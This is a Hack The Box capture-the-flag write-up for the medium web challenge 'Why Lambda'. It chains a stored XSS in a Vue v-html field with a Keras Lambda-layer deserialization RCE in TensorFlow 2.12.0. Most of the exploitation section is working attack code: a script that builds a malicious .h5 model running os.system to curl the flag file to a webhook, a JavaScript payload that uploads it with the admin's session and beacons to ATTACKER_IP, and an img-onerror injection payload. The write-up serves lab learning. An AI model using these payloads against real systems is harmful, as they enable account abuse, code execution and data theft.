---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "medium"
status: Documents
date_started: 2026-05-24
date_completed: 2026-05-24
tags:
  - htb
  - challenge
---

# Why Lambda

## Overview

> [!note] Challenge Scenario
>
> > It looks like the AI hype has reached further than we thought. Help us shut down this poor alien attempt at Machine Learning, we found their website with a restricted admin dashboard can you exploit it?
>
> A Flask + Vue.js web application behind nginx that serves a digit recognition ML model. Users can draw digits, get predictions, and submit complaints. An admin bot (Selenium Chrome) visits the dashboard after each complaint. The admin dashboard displays complaints and allows uploading new `.h5` Keras models. The uploaded model is loaded via `keras.models.load_model()` and evaluated against the MNIST test set.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

### Architecture

- **Frontend**: Vue.js (port 8080) with vue-router
- **Backend**: Flask (port 5000) with filesystem-based sessions
- **Proxy**: nginx (port 1337) routing `/api/*` to Flask, everything else to Vue
- **Base image**: `tensorflow/tensorflow:2.12.0` (Python 3.8)
- **Admin bot**: Selenium Chrome, logs in with random 32-char password, visits `/dashboard`, waits 10 seconds

### Session and CSRF configuration

```python
# app.py
app.config['SESSION_COOKIE_NAME'] = 'space_cookie'
app.config['SESSION_COOKIE_HTTPONLY'] = True
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'
```

CSRF protection uses a custom header check:

```python
# csrf.py
def csrf_protection(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        csrf_header = request.headers.get("X-SPACE-NO-CSRF")
        if csrf_header != "1":
            return jsonify({"error": "Invalid csrf token!"}), 403
        return f(*args, **kwargs)
    return decorated_function
```

Admin credentials are generated at container startup:

```bash
# entrypoint.sh
echo "ALIENT_USERNAME=zaphod_beeblebrox" >> /app/backend/.env
echo "ALIENT_PASSWORD=$(cat /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 32 | head -n 1)" >> /app/backend/.env
```

### Vulnerability 1: Stored XSS via `prediction` field

The `/api/complaint` endpoint stores user-supplied `prediction` without sanitization:

```python
# app.py
@app.route("/api/complaint", methods=["POST"])
@csrf_protection
def submit_complaint():
    description = request.json.get("description", None)
    image_data = request.json.get("image_data", None)
    prediction = request.json.get("prediction", None)
    # ...
    complaints.add_complaint(description, image_data, prediction)
    Thread(target=complaints.check_complaints, args=(ALIEN_USERNAME, ALIENT_PASSWORD,)).start()
```

On the admin dashboard, `Dashboard.vue` interpolates `prediction` directly into HTML:

```javascript
// Dashboard.vue
getPredictionText(complaint) {
    return `<p>Our amazing model said the image represented the digit: <b>${complaint.prediction}</b></p>`;
}
```

This HTML is rendered via Vue's `v-html` directive in `ImageBanner.vue`:

```html
<!-- ImageBanner.vue -->
<span class="text" v-html="textContent"></span>
```

**Critical detail**: `<script>` tags do NOT execute when inserted via `innerHTML` (which `v-html` uses internally). The bypass is to use `<img onerror>` to dynamically create and append a `<script>` element that loads an external JS file.

### Vulnerability 2: Keras Lambda layer deserialization RCE

The model upload endpoint calls `test_model()` which uses `keras.models.load_model()`:

```python
# model.py
def test_model(path):
    m = keras.models.load_model(path)
    metrics = m.evaluate(X_test, Y_test)
    return {"loss":round(metrics[0], 3), "acc":round(metrics[1], 3)}
```

In TensorFlow 2.12.0, `load_model()` deserializes Lambda layers by:

1. Reading `model_config` JSON from `.h5` file attributes
2. For Lambda layers, extracting the `function` field: `[base64_marshal_code, defaults, closure]`
3. Decoding base64, calling `marshal.loads()` to reconstruct a code object
4. Creating a `types.FunctionType` from the code object
5. The function executes during `model.evaluate()` with the input tensor

### Vulnerability 3: HttpOnly bypass via browser context

The session cookie is HttpOnly, so `document.cookie` returns nothing. However, XSS running in the admin's browser can make authenticated `fetch()` requests to internal endpoints with `credentials: 'include'`, effectively using the admin's session without needing to read the cookie.

## Exploitation

### Step 1: Create malicious `.h5` model (in Docker)

The model must be created with Python 3.8 to match the marshal format of the target container:

```python
#!/usr/bin/env python3
"""Run inside: docker run --platform linux/amd64 --rm -v $(pwd):/work tensorflow/tensorflow:2.12.0 python3 /work/create_rce_model.py <WEBHOOK_URL>"""
import sys, os, json, marshal, codecs, shutil, base64
import numpy as np
import tensorflow as tf
import h5py


webhook_url = sys.argv[1] if len(sys.argv) > 1 else "WEBHOOK_PLACEHOLDER"

# Create clean model with Lambda layer
def identity(x):
    return x

model = tf.keras.Sequential([
    tf.keras.layers.InputLayer(input_shape=(784,)),
    tf.keras.layers.Lambda(identity),
    tf.keras.layers.Dense(10, activation='softmax')
])
model.compile(loss='categorical_crossentropy', metrics=['accuracy'], optimizer='adam')
model.save("/work/clean_base.h5")

# Create malicious function via exec to avoid closure issues
exec_code = f"""
def malicious(x):
    import os
    os.system("curl -s {webhook_url} --data-binary @/app/flag.txt")
    os.system("cp /app/flag.txt /app/backend/models/flag.txt 2>/dev/null")
    return x
"""
exec(exec_code)


# Serialize using Keras's format
func = malicious  # noqa: F821
raw_code = marshal.dumps(func.__code__)
b64_code = codecs.encode(raw_code, "base64").decode("ascii")

# Patch the model config in the .h5 file
shutil.copy("/work/clean_base.h5", "/work/rce_model.h5")
with h5py.File("/work/rce_model.h5", "r+") as f:
    config = json.loads(f.attrs['model_config'])
    for layer in config['config']['layers']:
        if layer['class_name'] == 'Lambda':
            # Format: [base64_marshal_code, defaults, closure]
            layer['config']['function'] = [b64_code, None, None]
    f.attrs['model_config'] = json.dumps(config)


# Output base64 for embedding in JS payload
with open("/work/rce_model.h5", "rb") as fh:
    data = fh.read()
b64_model = base64.b64encode(data).decode()
with open("/work/rce_model_b64.txt", "w") as fh:
    fh.write(b64_model)
```

### Step 2: Generate JavaScript payload

The `payload.js` file decodes the base64-encoded malicious `.h5` model and uploads it to the internal model endpoint using the admin's session:

```javascript
(function () {
  var b64 = "<BASE64_ENCODED_MALICIOUS_H5_MODEL>";
  var raw = atob(b64);
  var arr = new Uint8Array(raw.length);
  for (var i = 0; i < raw.length; i++) {
    arr[i] = raw.charCodeAt(i);
  }
  var file = new File([arr], "model.h5", { type: "application/octet-stream" });
  var formData = new FormData();
  formData.append("file", file);
  fetch("/api/internal/model", {
    method: "POST",
    body: formData,
    headers: { "X-SPACE-NO-CSRF": "1" },
    credentials: "include",
  })
    .then(function (r) {
      return r.text();
    })
    .then(function (t) {
      new Image().src = "http://ATTACKER_IP/exfil?r=" + encodeURIComponent(t);
    });
})();
```

### Step 3: Host payload and submit XSS complaint

Host `payload.js` and a webhook receiver on an attacker-controlled server:

```python
# webhook_server.py - serves files and logs POST requests
python3 -m http.server 80  # or use the custom webhook_server.py
```

### Step 4: Trigger the exploit chain

```python
#!/usr/bin/env python3
import requests

TARGET = "http://TARGET_IP:PORT"
ATTACKER_IP = "http://ATTACKER_IP"

headers = {
    "Content-Type": "application/json",
    "X-SPACE-NO-CSRF": "1"
}

# XSS payload: <script> tags don't execute in innerHTML/v-html
# Use <img onerror> to dynamically create and append a <script> element
xss_prediction = (
    '</b><img src=x onerror="var s=document.createElement(\'script\');'
    f"s.src='{ATTACKER_IP}/payload.js';"
    'document.head.appendChild(s);"><b>'
)


complaint_data = {
    "description": "The model prediction seems wrong",
    "image_data": "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
    "prediction": xss_prediction
}

resp = requests.post(f"{TARGET}/api/complaint", json=complaint_data, headers=headers)
print(f"Complaint submitted: {resp.status_code}")
# Admin bot visits dashboard in ~10s -> XSS fires -> model uploaded -> Lambda RCE -> flag exfiltrated
```

### Exploit flow

```
1. Submit complaint with XSS in prediction field
2. Admin bot (Selenium) logs in and visits /dashboard
3. Dashboard renders complaint -> v-html executes <img onerror>
4. onerror creates <script> element loading payload.js from attacker server
5. payload.js decodes base64 .h5 model, creates File object
6. fetch() POSTs model to /api/internal/model with admin's session cookie + X-SPACE-NO-CSRF header
7. Server saves .h5 file and calls test_model() -> keras.models.load_model()
8. Lambda layer deserializes marshalled code -> os.system() executes
9. Flag is curled to attacker's webhook server
```

### What didn't work

- **`<script>` tags in v-html**: `innerHTML` does not execute `<script>` elements per the HTML5 spec. Must use `<img onerror>` to dynamically create and append a script element.
- **Creating `.h5` model on Python 3.14**: Marshal format is version-specific. Python 3.14 bytecode is incompatible with Python 3.8 in the TF 2.12.0 container. Must build the model inside the matching Docker image.
- **Storing marshalled defaults/closure**: Keras `func_load` expects raw JSON values (`None`) for defaults and closure, not marshalled bytes. Format is `[base64_marshal_code, None, None]`.
- **Cookie theft via `document.cookie`**: HttpOnly flag prevents JavaScript access. Instead, use the XSS to make authenticated requests directly from the admin's browser context.

## Flag

`HTB{...}`
